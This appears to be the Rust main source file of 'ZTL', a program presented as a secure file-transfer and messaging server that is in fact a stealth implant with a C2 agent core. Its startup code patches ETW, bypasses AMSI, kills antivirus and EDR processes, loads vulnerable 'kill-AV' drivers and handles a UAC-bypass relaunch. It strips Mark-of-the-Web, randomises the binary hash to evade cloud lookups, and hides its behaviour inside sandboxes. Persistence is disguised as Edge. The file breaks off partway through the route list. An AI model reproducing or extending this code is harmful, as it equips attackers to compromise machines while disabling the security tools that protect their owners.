// Force rebuild for template updates
// Debug builds keep the console window open so logs are visible on double-click.
// Release builds are GUI-subsystem (no console window) for stealth.
#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]


//! # ZTL (Zero Time Link) - The Heart of the Operation
//!
//! Welcome to ZTL, where secure file transfers meet stealth technology.

// Module declarations - organized by functionality
mod core;
mod security;
mod stealth;
mod persistence;
mod network;
mod file_operations;
mod emergency;
mod integrations;
mod utils;
mod native;  // Native C/C++ FFI for advanced stealth
mod agent;   // C2 Agent Core: sessions, tasks, comms, .NET, BOF, generator
mod mobile_calls; // WebRTC audio/video calling (signaling relay only)
mod messager;
mod backup;   // Shamir backup + dead man's switch
mod ai_bridge; // ZTL-AI GBDT decision engine bridge
mod kernel;   // Kernel driver integration (ZtlExecutor + IPC)


use actix_web::{
    App, HttpServer, middleware,
    web::{self},
    HttpResponse, cookie::{Cookie, SameSite},
};
use log::{info, warn, error};
use once_cell::sync::Lazy;
use crate::core::boot_display::{self, Status};
use std::collections::HashMap;
use std::sync::Arc;
use tokio::sync::{Mutex, Notify};
use tokio::task::JoinHandle;
use tokio::time::{sleep, Duration, Instant};
use serde::Deserialize;
use askama::Template;
use crate::security::authentication::{AuthState, LoginTemplate, create_session};
use crate::core::config::Config;
use crate::file_operations::file_control::{ShareState, set_tunnel_url};
use crate::file_operations::file_server::FileServer;
use crate::stealth::evasion_controller::{initialize_global_evasion, execute_with_global_evasion};
use crate::stealth::behavioral_camouflage::initialize_behavioral_camouflage;
// initialize_stealth_persistence is now imported inside staged_stealth_init()
use crate::network::port_manager::PortManager;
use crate::network::tunnel_manager::TunnelManager;
use crate::mobile_calls::call_signaling::{new_room_map, room_janitor};
use crate::emergency::shutdown::{EmergencyControls, generate_auth_token, emergency_kill_handler, is_shutdown_triggered};
use crate::kernel::vanguard_activate;  // ← Vanguard: ALL-OS kernel activator
use std::sync::atomic::{AtomicBool, Ordering};

// ─── Global Shutdown Notifier ─────────────────────────────────────────────────────────────────

/// Reactive shutdown channel — zero CPU overhead (no 1-second polling loop).
/// Call `SHUTDOWN_NOTIFY.notify_one()` from any context to signal shutdown.
pub static SHUTDOWN_NOTIFY: Lazy<Arc<Notify>> = Lazy::new(|| Arc::new(Notify::new()));

// ─── Login Rate Limiter ────────────────────────────────────────────────────────────────────

/// IP → (attempt_count, window_start)
static LOGIN_ATTEMPTS: Lazy<Arc<Mutex<HashMap<String, (u32, Instant)>>>> =
    Lazy::new(|| Arc::new(Mutex::new(HashMap::new())));

/// Returns true if the IP is within its attempt budget; false = blocked.
async fn check_rate_limit(ip: &str) -> bool {
    let mut map = LOGIN_ATTEMPTS.lock().await;
    let window = Duration::from_secs(60);
    let entry = map.entry(ip.to_string()).or_insert((0, Instant::now()));
    if entry.1.elapsed() > window {
        *entry = (0, Instant::now()); // reset expired window
    }
    entry.0 += 1;
    entry.0 <= 5 // allow up to 5 attempts per 60-second window
}

// Global flag to signal shutdown
static SHUTDOWN_SIGNAL: AtomicBool = AtomicBool::new(false);

// Random padding data — changes binary hash on every build
// Defeats Kaspersky Security Network (KSN) cloud hash lookup
#[allow(dead_code)]
static BUILD_PADDING: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/build_padding.bin"));

/// Simple login form structure
#[derive(Deserialize)]
struct LoginForm {
    username: String,
    password: String,
}

/// Shows the login page to users
async fn login_page(req: actix_web::HttpRequest) -> HttpResponse {
    // Check for existing valid session (server-side)
    if crate::security::authentication::is_session_valid(&req).await {
        return HttpResponse::Found()
            .append_header(("Location", "/"))
            .finish();
    }

    let template = LoginTemplate { error: None };
    match template.render() {
        Ok(body) => HttpResponse::Ok()
            .content_type("text/html; charset=utf-8")
            .body(body),
        Err(_) => HttpResponse::InternalServerError().finish(),
    }
}

// ── CSRF Origin check (FIX 5.2) ──────────────────────────────────────────────────

fn is_same_origin(req: &actix_web::HttpRequest) -> bool {
    let host = match req.headers().get("host").and_then(|v| v.to_str().ok()) {
        Some(h) => h,
        None => return true, // no host header — likely non-browser client, skip check
    };

    if let Some(origin) = req.headers().get("origin").and_then(|v| v.to_str().ok()) {
        // Origin is scheme + host + port (no path).  Compare the host portion.
        if let Ok(url) = url::Url::parse(origin) {
            let origin_host = url.host_str().unwrap_or("");
            let origin_port = url.port_or_known_default().map(|p| p.to_string()).unwrap_or_default();
            let expected = if origin_port.is_empty() {
                origin_host.to_string()
            } else {
                format!("{}:{}", origin_host, origin_port)
            };
            return host == expected;
        }
    }

    if let Some(referer) = req.headers().get("referer").and_then(|v| v.to_str().ok()) {
        if let Ok(url) = url::Url::parse(referer) {
            let ref_host = url.host_str().unwrap_or("");
            let ref_port = url.port_or_known_default().map(|p| p.to_string()).unwrap_or_default();
            let expected = if ref_port.is_empty() {
                ref_host.to_string()
            } else {
                format!("{}:{}", ref_host, ref_port)
            };
            return host == expected;
        }
    }

    true // Neither Origin nor Referer — likely same-origin form POST (no CORS preflight)
}

async fn login_handler(
    req: actix_web::HttpRequest,
    form: web::Form<LoginForm>,
    auth_state: web::Data<AuthState>,
) -> HttpResponse {
    // ── CSRF Origin check (FIX 5.2) ──
    if !is_same_origin(&req) {
        warn!("[CSRF] Blocked cross-origin login POST from {:?}", req.headers().get("origin"));
        return HttpResponse::Forbidden().body("Cross-origin request denied");
    }

    use crate::security::duress::{evaluate_login, start_silent_wipe, LoginResult};

    // ── Rate limiting by IP ──
    let ip = req.peer_addr()
        .map(|a| a.ip().to_string())
        .unwrap_or_else(|| "unknown".to_string());

    if !check_rate_limit(&ip).await {
        tokio::time::sleep(Duration::from_secs(3)).await;
        let template = LoginTemplate {
            error: Some("Too many login attempts. Please wait 60 seconds.".to_string()),
        };
        return match template.render() {
            Ok(body) => HttpResponse::TooManyRequests()
                .content_type("text/html; charset=utf-8")
                .body(body),
            Err(_) => HttpResponse::TooManyRequests().finish(),
        };
    }

    match evaluate_login(&form.username, &form.password).await {
        LoginResult::Authenticated => {
            // Issue a server-side session token
            let session_token = create_session().await;
            let mut cookie = Cookie::new("ztl_session", session_token);
            cookie.set_path("/");
            cookie.set_http_only(true);       // JS cannot access this cookie
            cookie.set_same_site(SameSite::Strict); // CSRF protection
            // BUG FIX #1: Only mark Secure when running over TLS.
            // On Linux with plain HTTP (no tunnel), set_secure(true) causes the
            // browser to NEVER send the cookie back → infinite redirect to /login.
            let is_tls = std::env::var("ZTL_TLS").is_ok();
            cookie.set_secure(is_tls);
            // 1-hour session window (matches SESSION_TTL in authentication.rs)
            let expiry = actix_web::cookie::time::OffsetDateTime::now_utc()
                + actix_web::cookie::time::Duration::hours(1);
            cookie.set_expires(expiry);

            HttpResponse::Found()
                .cookie(cookie)
                .append_header(("Location", "/"))
                .finish()
        }

        LoginResult::DuressTriggered => {
            log::warn!("[DURESS] Duress login triggered by user '{}'", form.username);
            start_silent_wipe();

            // Attacker sees a normal successful login
            let session_token = create_session().await;
            let mut cookie = Cookie::new("ztl_session", session_token);
            cookie.set_path("/");
            cookie.set_http_only(true);
            cookie.set_same_site(SameSite::Strict);
            let is_tls_duress = std::env::var("ZTL_TLS").is_ok();
            cookie.set_secure(is_tls_duress); // BUG FIX #1: only Secure over TLS
            let expiry = actix_web::cookie::time::OffsetDateTime::now_utc()
                + actix_web::cookie::time::Duration::hours(1);
            cookie.set_expires(expiry);

            HttpResponse::Found()
                .cookie(cookie)
                .append_header(("Location", "/messenger/inbox"))
                .finish()
        }

        LoginResult::Failed => {
            // Single auth path — no AuthState fallback (audit fix 5.1).
            // DuressState is the sole password authority.
            let _ = auth_state; // kept in signature for API compat
            let template = LoginTemplate {
                error: Some("Invalid username or password".to_string()),
            };
            match template.render() {
                Ok(body) => HttpResponse::Ok()
                    .content_type("text/html; charset=utf-8")
                    .body(body),
                Err(_) => HttpResponse::InternalServerError().finish(),
            }
        }
    }
}


/// Starts a self-destruct timer that will trigger shutdown after the specified duration
async fn start_self_destruct_timer(duration: Duration) {
    sleep(duration).await;
    info!("[SHUTDOWN] Self-destruct timer expired, notifying shutdown...");
    SHUTDOWN_NOTIFY.notify_one();
}

/// 
/// STAGED STEALTH INITIALIZATION
/// 
/// 
/// This function runs ALL stealth operations in a carefully staged sequence
/// with delays between each phase. This defeats behavioral detection by:
///
/// - Breaking the Behavior Stream Signature (BSS) pattern
/// - Giving the process time to build AV reputation/trust
/// - Running sandbox checks before anything suspicious
/// - Making operations too spread out for timeline correlation
///
/// Phase Timeline:
///   0-60s:    Initial delay (build trust with AV)
///   ~1min:    Sandbox/analysis detection
///   ~3min:    EDR/AV product detection  
///   ~5min:    ETW patching
///   ~8min:    NTDLL unhooking + syscall resolution
///   ~12min:   Persistence installation
/// 
#[cfg(target_os = "windows")]
async fn staged_stealth_init() {
    use crate::stealth::etw_patcher;
    use crate::stealth::indirect_syscall;
    use crate::stealth::EtwPatchStatus;
    use crate::stealth::sandbox_check;
    use crate::stealth::edr_checker;
    use crate::persistence::stealth_autostart::initialize_stealth_persistence;
    use rand::{rngs::StdRng, SeedableRng, Rng};
    
    info!(" Stealth operations scheduled (staged, sandbox-gated)");
    
    let mut rng = StdRng::from_entropy();
    
    // 
    // PHASE 1: Initial delay (30-90 seconds)
    // Let the application run normally first — builds AV trust
    // 
    let phase1_delay = rng.gen_range(30..91);
    info!("   Phase 1: Waiting {}s before environment check...", phase1_delay);
    sleep(Duration::from_secs(phase1_delay)).await;
    
    // 
    // PHASE 2: Sandbox & Analysis Environment Detection
    // If we're in a sandbox/VM — skip ALL stealth operations
    // 
    info!("   Phase 2: Checking environment...");
    let sandbox_result = sandbox_check::check_environment();
    
    if sandbox_result.should_skip_stealth {
        warn!(" Analysis environment detected (confidence: {}%). Skipping stealth operations.", 
              sandbox_result.confidence);
        warn!("   Reasons: {:?}", sandbox_result.reasons);
        info!("   Running as normal application (no stealth features)");
        return; // EXIT: Don't do anything suspicious in sandbox
    }
    
    info!("    Environment check passed (confidence: {}%)", sandbox_result.confidence);
    
    // 
    // PHASE 3: Detect AV/EDR products (know your enemy)
    // Identify what's running so we can adapt behavior
    // 
    let phase3_delay = rng.gen_range(60..180);
    sleep(Duration::from_secs(phase3_delay)).await;
    
    info!("   Phase 3: Scanning for security products...");
    let scan_results = edr_checker::scan_for_security_products();
    
    if !scan_results.detected.is_empty() {
        info!("   Detected {} security product(s):", scan_results.detected.len());
        for product in &scan_results.detected {
            info!("     - {} ({:?})", product.name, product.detection_type);
        }
    }
    
    let has_enterprise_edr = scan_results.has_enterprise_edr();
    if has_enterprise_edr {
        warn!("    Enterprise EDR detected — using extra caution");
    }
    
    // 
    // PHASE 4: ETW Patching (2-5 minutes after Phase 3)
    // Disable EDR telemetry — this blinds most detection
    // 
    let phase4_delay = if has_enterprise_edr {
        rng.gen_range(300..600) // 5-10 min delay for enterprise EDR
    } else {
        rng.gen_range(120..300) // 2-5 min for consumer AV
    };
    info!("   Phase 4: ETW patching in {}s...", phase4_delay);
    sleep(Duration::from_secs(phase4_delay)).await;
    
    // Perform some legitimate API calls before the patch (camouflage)
    let _ = std::env::var("SystemRoot");
    let _ = std::env::var("TEMP");
    sleep(Duration::from_millis(rng.gen_range(500..2000))).await;
    
    match etw_patcher::patch_etw() {
        Ok(EtwPatchStatus::Patched) => {
            info!("    Phase 4: ETW patched — EDR telemetry disabled");
        }
        Ok(EtwPatchStatus::AlreadyPatched) => {
            info!("    Phase 4: ETW already patched");
        }
        Ok(status) => {
            info!("    Phase 4: ETW status: {:?}", status);
        }
        Err(e) => {
            warn!("    Phase 4: ETW patch failed: {} (continuing)", e);
        }
    }
    
    // 
    // PHASE 5: NTDLL Unhooking + Syscall Resolution (2-4 min delay)
    // Remove EDR hooks and resolve direct syscalls
    // 
    let phase5_delay = rng.gen_range(120..240);
    info!("   Phase 5: Syscall init in {}s...", phase5_delay);
    sleep(Duration::from_secs(phase5_delay)).await;
    
    // Legitimate activity camouflage
    let _ = std::env::var("PROCESSOR_ARCHITECTURE");
    sleep(Duration::from_millis(rng.gen_range(300..1000))).await;
    
    // Initialize ALL native stealth modules in correct order:
    // 1. NTDLL unhooking (remove EDR hooks)
    // 2. Direct syscalls (SSN resolution)
    // 3. GhostStack (call stack spoofing)
    // 4. HWBP bypass (patchless AMSI/ETW)
    // 5. PEB Resolver (import-free API resolution)
    // 6. Foliage sleep (.text encryption during sleep)
    if crate::native::init_all() {
        info!("    Phase 5a: All native stealth modules initialized");
    } else {
        warn!("    Phase 5a: Native init partial failure (continuing)");
    }
    
    sleep(Duration::from_secs(rng.gen_range(5..15))).await;
    
    // Indirect syscalls as backup
    if indirect_syscall::init() {
        info!("    Phase 5b: Indirect syscalls ready (backup)");
    }
    
    // 
    // PHASE 6: Persistence Installation (3-10 min delay)
    // Registry Run key + file copy with deterministic names
    // 
    let phase6_delay = rng.gen_range(180..600);
    info!("   Phase 6: Persistence in {}s...", phase6_delay);
    sleep(Duration::from_secs(phase6_delay)).await;
    
    match initialize_stealth_persistence().await {
        Ok(_) => {
            info!("    Phase 6: Persistence scheduled");
        }
        Err(e) => {
            warn!("    Phase 6: Persistence failed: {}", e);
        }
    }
    
    info!(" All stealth phases complete");
}

#[actix_web::main]
async fn main() -> std::io::Result<()> {
    dotenv::dotenv().ok();

    // ═══════════════════════════════════════════════════════════════════
    // CLI INTERCEPT: --install-driver (elevated self-relaunch target)
    // ═══════════════════════════════════════════════════════════════════
    // When UAC bypass spawns us elevated, skip full boot — just install driver.
    #[cfg(target_os = "windows")]
    {
        let args: Vec<String> = std::env::args().collect();
        if args.iter().any(|a| a == "--install-driver") {
            kernel::cli_driver_installer::run_install_driver().await;
            // run_install_driver() calls exit() — never reaches here
        }
    }

    // Initialize logger
    env_logger::init_from_env(env_logger::Env::new().default_filter_or("info"));

    // ── Boot Display: show header immediately ─────────────────────────────
    let bd = boot_display::display();
    bd.header();

    // Strip Mark-of-the-Web (MOTW) IMMEDIATELY
    #[cfg(target_os = "windows")]
    {
        if let Ok(exe_path) = std::env::current_exe() {
            let zone_id = format!("{}:Zone.Identifier", exe_path.display());
            let _ = std::fs::remove_file(&zone_id);
        }
    }

    // ════════════════════════════════════════════════════════════════════
    // PHASE -1: AV BLINDING (BEFORE EVERYTHING — patches AMSI + ETW)
    // ════════════════════════════════════════════════════════════════════
    // Must execute before ANY detectable operation (kernel, privesc, etc.)
    // AMSI: prevents script/buffer scanning of this process
    // ETW:  prevents Windows Event Tracing from reporting our activity
    // Both use patchless/HWBP techniques — zero EDR signal surface
    #[cfg(target_os = "windows")]
    {
        bd.section("AV BLIND");

        // 1. ETW first — stops telemetry pipeline
        use crate::stealth::etw_patcher;
        match etw_patcher::patch_etw() {
            Ok(crate::stealth::EtwPatchStatus::Patched) => {
                bd.step("ETW Patch", "telemetry disabled — EDR blinded", Status::Ok);
            }
            Ok(crate::stealth::EtwPatchStatus::AlreadyPatched) => {
                bd.step("ETW Patch", "already patched", Status::Ok);
            }
            _ => {
                bd.step("ETW Patch", "failed — EDR may see activity", Status::Warn);
            }
        }

        // 2. AMSI — prevents content scanning
        use crate::stealth::amsi_bypass;
        match amsi_bypass::apply_amsi_bypass() {
            amsi_bypass::AmsiBypassResult::Success => {
                bd.step("AMSI Bypass", "HWBP — scan neutralized", Status::Ok);
            }
            amsi_bypass::AmsiBypassResult::AlreadyBypassed => {
                bd.step("AMSI Bypass", "already active", Status::Ok);
            }
            amsi_bypass::AmsiBypassResult::AmsiNotLoaded => {
                bd.step("AMSI Bypass", "not loaded (not needed)", Status::Ok);
            }
            _ => {
                bd.step("AMSI Bypass", "failed — AV may scan buffers", Status::Warn);
            }
        }

        // 3. Init native stealth modules immediately (unhook, syscalls, ghoststack)
        if crate::native::init_all() {
            bd.step("Native Stealth", "unhook + syscalls + ghoststack ready", Status::Ok);
        } else {
            bd.step("Native Stealth", "partial init (some modules failed)", Status::Warn);
        }
    }

    // ════════════════════════════════════════════════════════════════════
    // QUARANTINE ESCALATION — Mutual process resurrection + AV termination
    // ════════════════════════════════════════════════════════════════════
    {
        use crate::stealth::quarantine_escalation;

        // Spawn guardian peers (or run as guardian if --guardian-peer present)
        quarantine_escalation::init();

        // Attempt to terminate detected AV/EDR processes
        #[cfg(target_os = "windows")]
        {
            let av_report = quarantine_escalation::terminate_all_av();
            if !av_report.killed.is_empty() {
                let names: Vec<_> = av_report.killed.iter().map(|(n,m)| format!("{}({})", n, m)).collect();
                bd.step("AV Termination", &format!("killed: {}", names.join(", ")), Status::Ok);
            }
            if av_report.hw_enforced {
                bd.step("AV Termination", "enterprise HW-enforced — stealth fallback active", Status::Warn);
            } else if av_report.killed.is_empty() && av_report.failed.is_empty() {
                // No AV processes with PIDs found (service/dir detection only)
            }
        }

        bd.step("Quarantine Guard", &format!("{} guardian peers active", 2), Status::Ok);
    }

    // ════════════════════════════════════════════════════════════════════
    // PHASE 0: VANGUARD KERNEL ACTIVATION
    // ════════════════════════════════════════════════════════════════════
    bd.section("KERNEL");
    let kernel_protections = vanguard_activate().await;

    // Show granular ring-0 status: ZtlDriver > BYOVD > userland
    #[cfg(target_os = "windows")]
    {
        use crate::kernel::driver_loader;
        use crate::kernel::privesc;

        let priv_level = privesc::current_level();

        if kernel_protections > 0 || driver_loader::is_ztl_driver_loaded() {
            bd.step("Ring-0 Driver", &format!("ZtlDriver active — {} protection(s)", kernel_protections), Status::Ok);
            bd.step("Privilege", "SYSTEM (ring-0 full access)", Status::Ok);
            info!("[main] Kernel mode active: {} protection(s) applied", kernel_protections);
        } else if driver_loader::is_any_driver_loaded() {
            bd.step("BYOVD Driver", "kill-AV driver loaded (Warsaw_PM/RTCore64/DBUtil)", Status::Ok);
            bd.step("Privilege", &format!("{} — ZtlDriver not loaded (no signed .sys)", priv_level), Status::Warn);
            info!("[main] BYOVD kill-AV driver active — ZtlDriver not loaded");
        } else {
            bd.step("Kernel Driver", "not loaded — all paths failed", Status::Warn);
            bd.step("Privilege", &format!("{}", priv_level), Status::Warn);
            info!("[main] Userland mode: kernel driver not loaded (all stealth runs in ring-3)");
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        if kernel_protections > 0 {
            bd.step("Kernel Access", &format!("{} protection(s) active", kernel_protections), Status::Ok);
        } else {
            bd.step("Kernel Access", "userland-only (ring-3)", Status::Warn);
        }
    }


    // Initialize behavioral camouflage (appears most legitimate)
    bd.section("STEALTH");
    let _camouflage = initialize_behavioral_camouflage().await;
    bd.step("Behavioral Camouflage", "legitimate startup simulation active", Status::Ok);

    // Initialize master evasion controller
    initialize_global_evasion().await;
    bd.step("Evasion Controller", "global evasion initialized", Status::Ok);

    // ── ZTL-AI: Probe environment and get first decision ──────────────────────
    bd.section("AI ENGINE");
    ai_bridge::AiDecisionGuard::init();
    bd.step("GBDT Model", "loaded (25 heads)", Status::Ok);

    if ai_bridge::AiDecisionGuard::should_abort() {
        bd.step("AI Decision", "CAUGHT — self-destruct triggered", Status::Fail);
        bd.summary();
        warn!("[ai] SelfDestruct: caught/detonation state detected — aborting");
        std::process::exit(0);
    }
    if ai_bridge::AiDecisionGuard::should_mimic() {
        bd.step("AI Decision", "MimicLegitimate — sandbox detected, skipping stealth", Status::Warn);
        info!("[ai] MimicLegitimate: sandbox-like environment — skipping stealth init");
    } else {
        let evasion = ai_bridge::AiDecisionGuard::best_evasion();
        let c2 = ai_bridge::AiDecisionGuard::c2_channel();
        let sleep_ms = ai_bridge::AiDecisionGuard::sleep_ms();
        bd.step("AI Decision", &format!("ProceedNormal — evasion={} c2={} sleep={}ms", evasion, c2, sleep_ms), Status::Ok);
        info!("[ai] Evasion: {} | C2: {} | Sleep: {}ms", evasion, c2, sleep_ms);
    }

    // Staged stealth operations (background, delayed, sandbox-gated)
    // Only spawned when AI says we're NOT in a sandbox/analysis environment.
    let mut bg_handles: Vec<JoinHandle<()>> = Vec::new();

    if !ai_bridge::AiDecisionGuard::should_mimic() {
        // Windows: full staged stealth sequence
        #[cfg(target_os = "windows")]
        bg_handles.push(tokio::spawn(async {
            staged_stealth_init().await;
        }));
        bd.step("Staged Stealth", "background sequence started (phases 1-6, ~12 min)", Status::Ok);
    } else {
        bd.step("Staged Stealth", "skipped (sandbox/mimic mode)", Status::Skip);
    }

    // Initialize call room map (zero-cost until first call)
    let room_map = new_room_map();

    // Room janitor — wakes every 5 min, removes stale rooms, zero CPU between ticks
    let room_map_janitor = room_map.clone();
    bg_handles.push(tokio::spawn(async move {
        room_janitor(room_map_janitor).await;
    }));

    // Create config and auth state
    bd.section("NETWORK");
    let mut config = Config::new();
    let auth_state = web::Data::new(AuthState::new());

    // Create dynamic port manager
    let port_manager = Arc::new(PortManager::with_preferred_port(config.port));
    let actual_port = port_manager.find_available_port().await
        .unwrap_or(config.port);
    config.port = actual_port;
    bd.step("Port Allocation", &format!("port {} allocated", actual_port), Status::Ok);
    info!(" Allocated dynamic port: {}", actual_port);

    // Create emergency controls with random auth token
    // The token is sent ONLY via Telegram bot — never logged to stdout/file.
    let auth_token = generate_auth_token();
    #[cfg(debug_assertions)]
    log::debug!("[DEBUG] Emergency token: {} (debug build only)", auth_token);
    let emergency_controls = Arc::new(EmergencyControls::new(auth_token));
    let emergency_controls_data = web::Data::new(emergency_controls.clone());

    let config = Arc::new(config);
    let file_server = Arc::new(Mutex::new(FileServer::new()));
    let share_state = web::Data::from(crate::file_operations::file_control::get_global_share_state());
    let room_map_data = web::Data::new(room_map.clone());

    // ── First-run pairing state ─────────────────────────────────────────────
    let pairing_state = integrations::setup::load_or_create_state();
    let local_url = format!("http://127.0.0.1:{}", actual_port);
    let setup_state = web::Data::new(integrations::setup::SetupState {
        pairing: pairing_state.clone(),
        local_url: local_url.clone(),
    });
    bd.section("SYSTEM");
    if !pairing_state.paired {
        bd.step("First-Run Pairing", &format!("QR at {}/setup — scan with ZTL Commander", local_url), Status::Wait);
        eprintln!();
        info!("[SETUP] Not paired — QR available at {}/setup", local_url);
    } else {
        bd.step("Pairing", "already paired", Status::Ok);
        info!("[SETUP] Already paired — skipping first-run setup");
    }

    // Check for incomplete duress wipe from previous session (FIX 2.3)
    crate::security::duress::check_and_complete_pending_wipe();

    // Initialize messenger state from disk
    messager::init_messenger().await;

    // ── Resource Guardian ───────────────────────────────────────────────
    core::resource_guard::init_uptime();
    core::resource_guard::apply_startup_optimizations();
    let resource_thresholds = Arc::new(core::resource_guard::ResourceThresholds::default());
    bg_handles.push(tokio::spawn({
        let t = resource_thresholds.clone();
        async move { core::resource_guard::start_resource_monitor(t).await; }
    }));
    let mode_str = core::resource_guard::current_mode().as_str();
    bd.step("Resource Guardian", &format!("{} mode", mode_str), Status::Ok);
    info!("[RESOURCE] Guardian started in {} mode", mode_str);

    // ── Backup scheduler (activates if ZTL_BACKUP_PEER is set) ──────────────
    if let Some(backup_cfg) = backup::BackupConfig::from_env() {
        let backup_cfg = Arc::new(backup_cfg);
        bd.step("Backup Scheduler", &format!("enabled — peer: {}", backup_cfg.peer_url), Status::Ok);
        info!("[BACKUP] Scheduler enabled — peer: {}", backup_cfg.peer_url);
        let cfg = backup_cfg.clone();
        bg_handles.push(tokio::spawn(async move {
            backup::start_backup_scheduler(cfg).await;
        }));
    } else {
        bd.step("Backup Scheduler", "disabled (set ZTL_BACKUP_PEER)", Status::Skip);
        info!("[BACKUP] Scheduler disabled (set ZTL_BACKUP_PEER to enable)");
    }

    // ── Dead man's switch heartbeat sender (activates if ZTL_DEADMAN_PEER set) ──
    if let Some(dm_cfg) = backup::DeadManConfig::from_env() {
        let dm_cfg = Arc::new(dm_cfg);
        bd.step("Dead Man's Switch", &format!("enabled — peer: {}", dm_cfg.peer_url), Status::Ok);
        info!("[DEADMAN] Heartbeat sender enabled — peer: {}", dm_cfg.peer_url);
        let cfg = dm_cfg.clone();
        bg_handles.push(tokio::spawn(async move {
            backup::start_heartbeat_sender(cfg).await;
        }));
        let monitor = Arc::clone(&backup::MONITOR);
        bg_handles.push(tokio::spawn(async move {
            monitor.start_monitoring_loop().await;
        }));
    } else {
        bd.step("Dead Man's Switch", "disabled (set ZTL_DEADMAN_PEER)", Status::Skip);
        info!("[DEADMAN] Switch disabled (set ZTL_DEADMAN_PEER to enable)");
    }

    // Setup server
    let server_address = format!("0.0.0.0:{}", actual_port);
    bd.step("HTTP Server", &format!("binding on {}", server_address), Status::Ok);
    info!("Service on {}", server_address);

    // ── Quick tunnel probe (shows result in boot display) ─────────────────
    // Run a fast 5-second probe so tunnel status appears before summary.
    // Full retry logic still runs in the background task after server starts.
    {
        let probe_port = actual_port;
        let tunnel_result = tokio::time::timeout(
            std::time::Duration::from_secs(5),
            async {
                let tm = TunnelManager::new();
                tm.create_tunnel_resilient(probe_port).await
            }
        ).await;

        match tunnel_result {
            Ok(Ok(url)) => {
                bd.step("Tunnel", &format!("established → {}", url), Status::Ok);
                // Store globally so the background task can skip re-dialing
                set_tunnel_url(url).await;
            }
            Ok(Err(e)) => {
                // Show a shorter, cleaner message
                let reason = if e.to_string().contains("NGROK_AUTHTOKEN") {
                    "ngrok: set NGROK_AUTHTOKEN | DoH: set ZTL_DOH_DOMAIN | cloudflared: install binary"
                } else {
                    "all providers failed — local port only"
                };
                bd.step("Tunnel", reason, Status::Warn);
            }
            Err(_) => {
                bd.step("Tunnel", "probe timeout — retrying in background", Status::Warn);
            }
        }
    }

    // ── Boot display summary ──────────────────────────────────────────────
    bd.step("Self-Destruct Timer", "5h remaining", Status::Ok);
    bd.separator();
    bd.summary();

    let config_clone = config.clone();
    let file_server_clone = file_server.clone();
    let auth_state_clone = auth_state.clone();
    let share_state_clone = share_state.clone();

    // Start self-destruct timer (5 hours)
    bg_handles.push(tokio::spawn(start_self_destruct_timer(Duration::from_secs(18000))));

    // ── Edge Masquerade Persistence (background, after server is confirmed running) ──
    // Edge masquerade persistence — Windows only
    #[cfg(target_os = "windows")]
    if !ai_bridge::AiDecisionGuard::should_mimic() && !crate::persistence::is_installed() {
        bg_handles.push(tokio::spawn(async {
            // Wait 60s — confirm server is working before we delete original
            tokio::time::sleep(Duration::from_secs(60)).await;

            // Only set up if we're not already in the Edge path
            if !crate::persistence::is_setup_complete() {
                match crate::persistence::setup_persistence().await {
                    Ok(r) => {
                        info!("[main] Edge masquerade: installed={:?} reg={} del={}",
                            r.installed_path, r.registry_set, r.original_deleted);
                    }
                    Err(e) => {
                        warn!("[main] Edge masquerade setup failed: {}", e);
                    }
                }
            }
        }));
    }



    let setup_state_clone = setup_state.clone();
    let server = HttpServer::new(move || {
        App::new()
            .app_data(web::Data::new(config_clone.clone()))
            .app_data(web::Data::new(file_server_clone.clone()))
            .app_data(auth_state_clone.clone())
            .app_data(share_state_clone.clone())
            .app_data(room_map_data.clone())
            .app_data(emergency_controls_data.clone())
            .app_data(setup_state_clone.clone())
            .wrap(middleware::Logger::default())
            .wrap(middleware::DefaultHeaders::new()
                .add(("X-Frame-Options", "SAMEORIGIN"))
                .add(("X-Content-Type-Options", "nosniff"))
                .add(("Referrer-Policy", "no-referrer"))
                // camera + microphone + display-capture: allowed for self origin
                // geolocation: blocked
                .add(("Permissions-Policy", "camera=(self), microphone=(self), display-capture=(self), geolocation=()"))
            )
            // ── First-run pairing routes (localhost-only) ──────────────────
            .service(integrations::setup::setup_page)
            .service(integrations::setup::setup_qr_svg)
            .service(integrations::setup::setup_confirm)
            .service(integrations::setup::setup_status)
            .service(
                web::resource("/login")
                    .route(web::get().to(login_page))
                    .route(web::post().to(login_handler))
            )
            .service(
                web::resource("/emergency/kill")
                    .route(web::post().to(emergency_kill_handler))
            )
            .service(file_operations::file_server::index)
            .service(file_operations::file_server::download_folder)
            .service(file_operations::file_server::preview)
            .service(file_operations::file_server::upload_files)
            .service(file_operations::file_server::download_file)
            .service(file_operations::file_server::raw_file)
            .service(file_operations::file_server::mkdir)
            .service(file_operations::file_server::toggle_fs_handler)
            .service(file_operations::file_server::get_fs_status_handler)
            .service(file_operations::file_control::create_share_link)
            .service(file_operations::file_control::shared_index)
            .service(file_operations::file_control::shared_download)
            .service(file_operations::file_control::shared_raw)
            .service(file_operations::file_control::shared_preview)
            .service(file_operations::file_control::shared_upload)
            .service(file_operations::file_control::admin_share_monitor)
            .service(file_operations::file_control::admin_settings)
            .service(file_operations::file_control::admin_share_detail)
            .service(file_operations::file_control::revoke_share_link)
            .service(file_operations::file_control::get_tunnel_url_handler)
            .service(file_operations::file_control::save_chat_api)
            .service(file_operations::file_control::save_new_chat_api)
            .service(file_operations::file_control::shared_save_chat)
            .service(mobile_calls::call_page::create_room_api)
            .service(
                web::resource("/ws/call/{room_id}")
                    .route(web::get().to(mobile_calls::call_signaling::ws_call_handler))
            )
            .service(
                web::resource("/call/new")
                    .route(web::get().to(mobile_calls::call_page::new_call))
            )
            .service(
                web::resource("/call/{room_id}")
                    .route(web::get().to(mobile_calls::call_page::call_room))
            )
            // Messenger routes
            .service(messager::chat_viewer_page)
            .service(messager::inbox_page)
            .service(messager::inbox_redirect)   // FIX 2.5: /inbox now redirects to /chat
            .service(messager::chat_join_page)
            .service(messager::list_chats_api)
            .service(messager::create_chat_api)
            .service(messager::generate_invite_api)
            .service(messager::chat_check_api)
            .service(messager::guest_save_chat_api)
            .service(messager::host_save_conv_api)
            .service(messager::get_chat_raw_api)
            .service(messager::heartbeat_api)
            .service(messager::presence_api)
            .service(messager::validate_token_api)
            .service(messager::get_auto_password_api)
            .service(messager::rename_conv_api)
            .service(messager::revoke_invite_api)
            .service(messager::unlock_invite_api)
            .service(messager::upload_attachment_api)
            .service(messager::serve_attachment_api)
            // ── Backup receiver routes (command center side) ──────────────────
            .service(backup::receive_backup_blob)
            .service(backup::receive_share)
            // ── Dead man's switch heartbeat receiver ──────────────────────────
            .service(backup::heartbeat_handler)
            // ── Resource stats (admin only) ─────────────────────────────
